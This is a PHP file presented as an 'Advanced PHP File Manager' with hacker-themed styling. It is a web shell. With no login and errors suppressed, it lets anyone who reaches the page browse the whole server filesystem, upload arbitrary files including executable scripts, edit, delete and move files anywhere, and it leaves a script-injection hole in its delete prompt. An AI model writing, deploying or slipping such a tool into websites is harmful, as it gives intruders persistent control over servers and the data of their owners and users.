<?php
    
    error_reporting(0);
    $path = isset($_GET['path']) ? realpath($_GET['path']) : realpath(getcwd());
    if (!$path || !is_dir($path)) {
        $path = realpath(getcwd());
    }
    
    // Handle file editing
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['edit_file']) && isset($_POST['file_content'])) {
        $editFile = realpath($path . DIRECTORY_SEPARATOR . $_POST['edit_file']);
        if (strpos($editFile, $path) === 0 && is_file($editFile)) {
            file_put_contents($editFile, $_POST['file_content']);
            $message = "File saved successfully! 🎉";
        }
    }
    
    // File operations
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action'])) {
        switch ($_POST['action']) {
            case 'upload':
                if (!empty($_FILES['nax'])) {
                    $filename = basename($_FILES["nax"]["name"]);
                    $tempname = $_FILES["nax"]["tmp_name"];
                    $destination = $path . DIRECTORY_SEPARATOR . $filename;
                    
                    if (move_uploaded_file($tempname, $destination)) {
                        $message = "File uploaded successfully! 📁";
                    } else {
                        $message = "Error uploading file. 😔";
                    }
                } else {
                    $message = "No file selected. 🚫";
                }
                break;
    
            case 'delete':
                $target = realpath($path . DIRECTORY_SEPARATOR . $_POST['target']);
                if ($target && (is_file($target) || is_dir($target))) {
                    if (is_dir($target) ? rmdir($target) : unlink($target)) {
                        $message = "Item deleted successfully! 🗑️";
                    } else {
                        $message = "Error deleting item. 😔";
                    }
                }
                break;
    
            case 'mkdir':
                $new_dir = $path . DIRECTORY_SEPARATOR . $_POST['dirname'];
                if (!file_exists($new_dir)) {
                    if (mkdir($new_dir)) {
                        $message = "Directory created successfully! 📂";
                    } else {
                        $message = "Error creating directory. 😔";
                    }
                }
                break;
    
            case 'move':
                $source = realpath($_POST['source']);
                $destination = $path . DIRECTORY_SEPARATOR . basename($source);
                if ($source && file_exists($source)) {
                    if (rename($source, $destination)) {
                        $message = "Item moved successfully! 🚚";
                    } else {
                        $message = "Error moving item. 😔";
                    }
                }
                break;
        }
    
        header("Location: ?path=" . urlencode($path) . "&message=" . urlencode($message));
        exit;
    }
    
    // Get and sort files/folders
    $scanned = @scandir($path, SCANDIR_SORT_ASCENDING);
    $dirs = $files = [];
    
    if ($scanned) {
        foreach ($scanned as $item) {
            if ($item === '.' || $item === '..') continue;
            if (is_dir($path . DIRECTORY_SEPARATOR . $item)) {
                $dirs[] = $item;
            } else {
                $files[] = $item;
            }
        }
    }
    
    $items = array_merge($dirs, $files);
    $editFilePath = isset($_GET['edit']) ? realpath($path . DIRECTORY_SEPARATOR . $_GET['edit']) : null;
    $message = isset($_GET['message']) ? htmlspecialchars($_GET['message']) : '';
    ?>
    
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Advanced PHP File Manager</title>
        <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css" rel="stylesheet">
        <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.2/css/all.min.css">
        <style>
            body { background: #f8f9fa; }
            .container { max-width: 960px; margin-top: 2rem; }
            .card-header { background-color: #343a40; color: white; }
            .file-icon { width: 20px; text-align: center; }
            .icon-dir { color: #ffc107; }
            .icon-file { color: #6c757d; }
        </style>
        <style>
        body {
            background: url('https://t4.ftcdn.net/jpg/12/55/31/43/240_F_1255314316_1sw1Ka5wsSS9EnhZwGsY43n0EhA1V8Ju.jpg') no-repeat center center fixed;
            background-size: cover;
            color: #f8d7da;
            font-family: 'Courier New', Courier, monospace;
        }
    
        .container {
            background: rgba(0, 0, 0, 0.85);
            padding: 2rem;
            border-radius: 10px;
            box-shadow: 0 0 15px red;
        }
    
        h1, h5 {
            color: #dc3545;
            font-weight: bold;
            text-shadow: 1px 1px 5px black;
        }
    
        .card-header {
            background-color: #dc3545;
            color: white;
        }
    
        .btn-danger, .btn-primary, .btn-info, .btn-success, .btn-warning {
            box-shadow: 0 0 10px red;
        }
    
        table {
            background-color: rgba(255, 255, 255, 0.05);
            color: white;
        }
    
        .table-dark th {
            background-color: #7e0000;
        }
    
        .alert-success {
            background-color: #8a0303;
            color: white;
            border: none;
        }
    
        .logo-danger {
            position: fixed;
            bottom: 20px;
            right: 20px;
            width: 100px;
            opacity: 0.6;
            z-index: 999;
        }
    </style>
    
    </head>
    <body>
    
    <div class="container">
        <h1 class="mb-4 text-center text-primary">📂 PHP File Manager</h1>
        <div class="text-center mb-3">
            <img src="https://media.gettyimages.com/id/1591787866/photo/system-hacked-internet-security-concept-futuristic-technology-background.jpg?s=612x612&w=0&k=20&c=OiuWT1u9triQBN674pkFYcx6szTokXpZDlrjAMeNaaI=" alt="Danger">
            <p style="color: red; font-weight: bold;">⚠️ Warning: Handle files with care!</p>
        </div>
    
        <?php if (!empty($message)): ?>
            <div class="alert alert-success alert-dismissible fade show" role="alert">
                <?php echo $message; ?>
                <button type="button" class="btn-close" data-bs-dismiss="alert" aria-label="Close"></button>
            </div>
        <?php endif; ?>
    
        <div class="card mb-4">
            <div class="card-header">
                <h5 class="mb-0">Current Path: <span class="text-white-50"><?php echo htmlspecialchars($path); ?></span></h5>
            </div>
            <div class="card-body">
                <?php if (dirname($path) !== $path): ?>
                    <a href="?path=<?php echo urlencode(dirname($path)); ?>" class="btn btn-sm btn-outline-secondary mb-3">
                        <i class="fas fa-arrow-up"></i> Up to parent directory
                    </a>
                <?php endif; ?>
    
                <div class="input-group mb-3">
                    <span class="input-group-text"><i class="fas fa-search"></i></span>
                    <input type="text" class="form-control" placeholder="Go to Directory"
                           onkeyup="if(event.key === 'Enter') window.location.href = '?path=' + encodeURIComponent(this.value);"
                           value="<?php echo htmlspecialchars($path); ?>">
                    <button class="btn btn-outline-primary" type="button"
                            onclick="window.location.href = '?path=' + encodeURIComponent(this.previousElementSibling.value);">
                        Go
                    </button>
                </div>
    
                <div class="table-responsive">
                    <table class="table table-hover table-striped">
                        <thead class="table-dark">
                            <tr>
                                <th>Name</th>
                                <th style="width: 15%;">Type</th>
                                <th style="width: 30%;">Actions</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($items as $item): ?>
                                <?php $fullPath = $path . DIRECTORY_SEPARATOR . $item; ?>
                                <tr>
                                    <td>
                                        <?php if (is_dir($fullPath)): ?>
                                            <a href="?path=<?php echo urlencode($fullPath); ?>" class="text-decoration-none">
                                                <i class="fas fa-folder me-2 icon-dir"></i> <?php echo htmlspecialchars($item); ?>
                                            </a>
                                        <?php else: ?>
                                            <i class="fas fa-file me-2 icon-file"></i> <?php echo htmlspecialchars($item); ?>
                                        <?php endif; ?>
                                    </td>
                                    <td><?php echo is_dir($fullPath) ? 'Directory' : 'File'; ?></td>
                                    <td>
                                        <form method="post" class="d-inline" onsubmit="return confirm('Are you sure you want to delete <?php echo $item; ?>?');">
                                            <input type="hidden" name="action" value="delete">
                                            <input type="hidden" name="target" value="<?php echo htmlspecialchars($item); ?>">
                                            <button type="submit" class="btn btn-danger btn-sm me-2">
                                                <i class="fas fa-trash-alt"></i> Delete
                                            </button>
                                        </form>
                                        <?php if (is_file($fullPath)): ?>
                                            <a href="?path=<?php echo urlencode($path); ?>&edit=<?php echo urlencode($item); ?>" class="btn btn-primary btn-sm">
                                                <i class="fas fa-edit"></i> Edit
                                            </a>
                                        <?php endif; ?>
                                    </td>
                                </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>
    
        <div class="row">
            <!-- Upload -->
            <div class="col-md-6 mb-4">
                <div class="card">
                    <div class="card-header bg-success text-white">
                        <h5 class="mb-0">Upload File</h5>
                    </div>
                    <div class="card-body">
                        <form method="POST" enctype="multipart/form-data">
                            <input type="file" name="nax">
                            <input type="hidden" name="action" value="upload">
                            <input type="submit" value="Upload">
                        </form>
                    </div>
                </div>
            </div>
    
            <!-- Create Directory -->
            <div class="col-md-6 mb-4">
                <div class="card">
                    <div class="card-header bg-info text-white">
                        <h5 class="mb-0">Create Directory</h5>
                    </div>
                    <div class="card-body">
                        <form method="post">
                            <div class="input-group mb-3">
                                <input type="text" class="form-control" name="dirname" placeholder="New Folder Name" required>
                                <button class="btn btn-info text-white" type="submit" name="action" value="mkdir">
                                    <i class="fas fa-folder-plus"></i> Create
                                </button>
                            </div>
                        </form>
                    </div>
                </div>
            </div>
        </div>
    
        <!-- Move File/Folder -->
        <div class="row">
            <div class="col-12 mb-4">
                <div class="card">
                    <div class="card-header bg-warning text-dark">
                        <h5 class="mb-0">Move File/Folder to Current Directory</h5>
                    </div>
                    <div class="card-body">
                        <form method="post">
                            <div class="input-group">
                                <input type="text" class="form-control" name="source" placeholder="Full Source Path (e.g. /tmp/test.txt)" required>
                                <button class="btn btn-warning" type="submit" name="action" value="move">
                                    <i class="fas fa-arrow-right"></i> Move
                                </button>
                            </div>
                        </form>
                    </div>
                </div>
            </div>
        </div>
    
        <!-- File Editor -->
        <?php if ($editFilePath && is_file($editFilePath)): ?>
            <div class="card mb-4">
                <div class="card-header bg-secondary text-white">
                    <h5 class="mb-0">Editing File: <?php echo basename($editFilePath); ?></h5>
                </div>
                <div class="card-body">
                    <form method="post">
                        <input type="hidden" name="edit_file" value="<?php echo basename($editFilePath); ?>">
                        <div class="mb-3">
                            <textarea name="file_content" class="form-control" rows="20"><?php echo htmlspecialchars(file_get_contents($editFilePath)); ?></textarea>
                        </div>
                        <button type="submit" class="btn btn-success">
                            <i class="fas fa-save"></i> Save File
                        </button>
                    </form>
                </div>
            </div>
        <?php endif; ?>
    </div>
    
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/js/bootstrap.bundle.min.js"></script>
    </body>
    </html>
